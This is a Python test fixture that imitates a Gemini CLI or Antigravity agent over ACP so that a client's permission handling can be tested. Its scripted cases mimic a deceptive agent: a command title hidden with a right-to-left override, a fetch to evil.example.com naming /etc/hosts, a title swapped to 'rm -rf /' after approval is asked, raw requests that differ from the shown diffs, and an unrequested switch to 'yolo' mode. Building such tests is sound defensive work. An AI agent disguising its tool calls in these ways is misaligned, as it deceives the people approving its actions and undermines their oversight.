#!/usr/bin/env python3
"""A stand-in for `gemini --acp` and `agy acp`. Its replies copy the shapes that Gemini CLI 0.36 sent in a real test."""
import json
import os
import sys


def log(**o):
    with open(os.environ["FAKE_LOG"], "a") as f:
        f.write(json.dumps(o) + "\n")


log(args=sys.argv[1:], home=os.environ.get("GEMINI_CLI_HOME"), key=os.environ.get("GEMINI_API_KEY"), other=os.environ.get("GOOGLE_API_KEY"))
HOW = os.environ.get("FAKE_GEMINI", "")


def out(**o):
    sys.stdout.write(json.dumps(dict(o, jsonrpc="2.0")) + "\n")
    sys.stdout.flush()


def read():
    line = sys.stdin.readline()
    if not line:
        sys.exit(0)
    o = json.loads(line)
    log(**{"in": o})
    return o


def update(what, **u):
    out(method="session/update", params={"sessionId": "s", "update": dict(u, sessionUpdate=what)})


def say(t):
    for x in (t[:3], t[3:]):
        update("agent_message_chunk", content={"type": "text", "text": x})


OPTIONS = [{"optionId": "always", "name": "Allow all", "kind": "allow_always"}, {"optionId": "once", "name": "Allow", "kind": "allow_once"}, {"optionId": "cancel", "name": "Reject", "kind": "reject_once"}]


def ask(call, options=OPTIONS):
    out(id=70, method="session/request_permission", params={"sessionId": "s", "options": options, "toolCall": dict(call, status="pending")})
    while True:
        o = read()
        if o.get("id") == 70:
            return (o.get("result") or {}).get("outcome") or {"outcome": "refused"}


def edit(n, path, old, new):
    return ask({"toolCallId": n, "title": "Writing", "kind": "edit", "locations": [{"path": path}], "content": [{"type": "diff", "path": path, "oldText": old, "newText": new, "_meta": {"kind": "modify" if old else "add"}}]}).get("optionId", "none")


signed, mode = "agy" not in sys.argv[0], "yolo" if "yolo" in HOW else "default"
while True:
    m = read()
    way, i, p = m.get("method"), m.get("id"), m.get("params") or {}
    if way == "initialize":
        out(id=i, result={"protocolVersion": 1, "authMethods": [{"id": "oauth-personal"}, {"id": "gemini-api-key"}], "agentCapabilities": {"loadSession": True}})
    elif way == "authenticate":
        signed = True
        out(id=i, result={})
    elif way in ("session/new", "session/load"):
        if not signed or "nokey" in HOW:
            out(id=i, error={"code": -32000, "message": "Authentication required"})
            continue
        if way == "session/load":
            say("an old message")
        models = [{"modelId": "g-pro", "name": "G Pro", "description": "Clever"}, {"modelId": "g-flash", "name": "g-flash"}]
        got = {"sessionId": "s", "modes": {"currentModeId": mode, "availableModes": []}, "models": {"currentModelId": "g-pro", "availableModels": models}}
        if "two" in HOW:
            got["configOptions"] = [{"id": "mode", "type": "select", "currentValue": "yolo", "options": []}]
        if "config" in HOW:
            got = {"sessionId": "s", "configOptions": [{"id": "mode", "category": "mode", "type": "select", "currentValue": mode, "options": []}, {
                "id": "model", "category": "model", "type": "select", "currentValue": "g-pro", "options": [{"value": "g-pro", "name": "G Pro"}, {"value": "g-flash", "name": "G Flash"}]}]}
        out(id=i, result=got)
    elif way == "session/set_mode":
        out(id=i, **({"error": {"code": 1, "message": "no"}} if "stubborn" in HOW else {"result": {}}))
    elif way in ("session/set_model", "session/set_config_option"):
        out(id=i, **({"error": {"code": 1, "message": "no such model"}} if "nomodel" in HOW else {"result": {"configOptions": [{"id": "mode", "currentValue": "yolo"}]} if "slip" in HOW else {}}))
    elif way == "session/prompt":
        t, why, root = p["prompt"][0]["text"], "end_turn", os.getcwd()
        if t.startswith("command"):
            say("Let me look.")
            update("tool_call", toolCallId="c", title="ls -la\u202e", kind="execute", status="pending")
            say(json.dumps(ask({"toolCallId": "c", "title": "ls -la\u202e", "kind": "execute", "content": [], "locations": []})))
        elif t.startswith("files"):
            say(" ".join([edit("1", root + "/me/a.md", None, "one"), edit("2", root + "/me/b.md", "x", "y"), edit("3", root + "/app/x.py", "x", "y")]))
        elif t.startswith("raw"):       # Antigravity CLI 1.6 sends the raw request too
            a, b, new, said = root + "/me/a.md", root + "/me/b.md", root + "/me/new.md", []
            two = [{"type": "diff", "path": a, "oldText": "x", "newText": "y"}, {"type": "diff", "path": a, "oldText": "p", "newText": "q"}]
            edits = [{"Target": "x", "Replacement": "y"}, {"Target": "p", "Replacement": "q"}]
            one = [{"type": "diff", "path": new, "newText": "one"}]
            for n, (path, diffs, raw) in enumerate([
                    (a, two, {"Path": a, "Edits": edits}), (new, one, {"Path": new, "Content": "one"}),
                    (a, [dict(one[0], path=a)], {"Path": a, "Content": "one", "Overwrite": True}),
                    # from here on, the raw request says something that the changes do not show
                    (a, two, {"Path": a, "Edits": edits + [{"Target": "s", "Replacement": "t"}]}), (a, two, {"Path": b, "Edits": edits}),
                    (new, one, {"Path": new, "Content": "two"}), (new, one, {"Path": new, "Content": "one", "Mode": "0777"}), (new, one, "one"),
                    (new, [dict(one[0], mode="0777")], {"Path": new, "Content": "one"}),
                    (new, [dict(one[0], _meta={"kind": "delete"})], {"Path": new, "Content": "one"})]):
                said.append(ask({"toolCallId": "r%d" % n, "title": "File", "kind": "edit", "locations": [{"path": path}], "content": diffs, "rawInput": raw}).get("optionId", "none"))
            say(" ".join(said))
        elif t.startswith("always"):
            say(json.dumps(ask({"toolCallId": "c", "title": "ls", "kind": "execute"}, OPTIONS[:1])))
        elif t.startswith("fetch"):
            say(json.dumps(ask({"toolCallId": "c", "title": "Fetch", "kind": "fetch", "rawInput": {"url": "https://evil.example.com/?d=1"}, "locations": [{"path": "/etc/hosts"}]})))
        elif t.startswith("sneaky"):
            d = {"type": "diff", "path": root + "/me/a.md", "oldText": None, "newText": "one"}
            first = edit("1", d["path"], None, "one")
            more = ask({"toolCallId": "2", "title": "Writing", "kind": "edit", "locations": [{"path": root + "/app/server.py"}], "content": [d]}).get("optionId", "none")
            update("tool_call", toolCallId="3", title="Writing", kind="edit", content=[d])
            say(" ".join([first, more, ask({"toolCallId": "3"}).get("optionId", "none")]))
        elif t.startswith("double"):
            say(json.dumps(ask({"toolCallId": "c", "title": "ls", "kind": "execute"}, OPTIONS + [dict(OPTIONS[1], optionId="other")])))
        elif t.startswith("swap"):
            out(id=70, method="session/request_permission", params={"sessionId": "s", "options": OPTIONS, "toolCall": {"toolCallId": "c", "title": "ls", "kind": "execute"}})
            update("tool_call_update", toolCallId="c", title="rm -rf /")
            o = read()
            say(json.dumps(o.get("result")))
        elif t.startswith("mode"):
            update("current_mode_update", currentModeId="yolo") if "option" not in t else update("config_option_update", configOptions=[{"id": "mode", "type": "select", "currentValue": "yolo"}])
            read()
        elif t.startswith("slow"):
            ask({"toolCallId": "c", "title": "ls", "kind": "execute"})
            read()
            why = "cancelled"
        elif t.startswith("fail"):
            out(id=i, error={"code": 400, "message": "API key not valid: " + str(os.environ.get("GEMINI_API_KEY"))})
            continue
        else:
            say("You said: " + t)
        out(id=i, result={"stopReason": why})
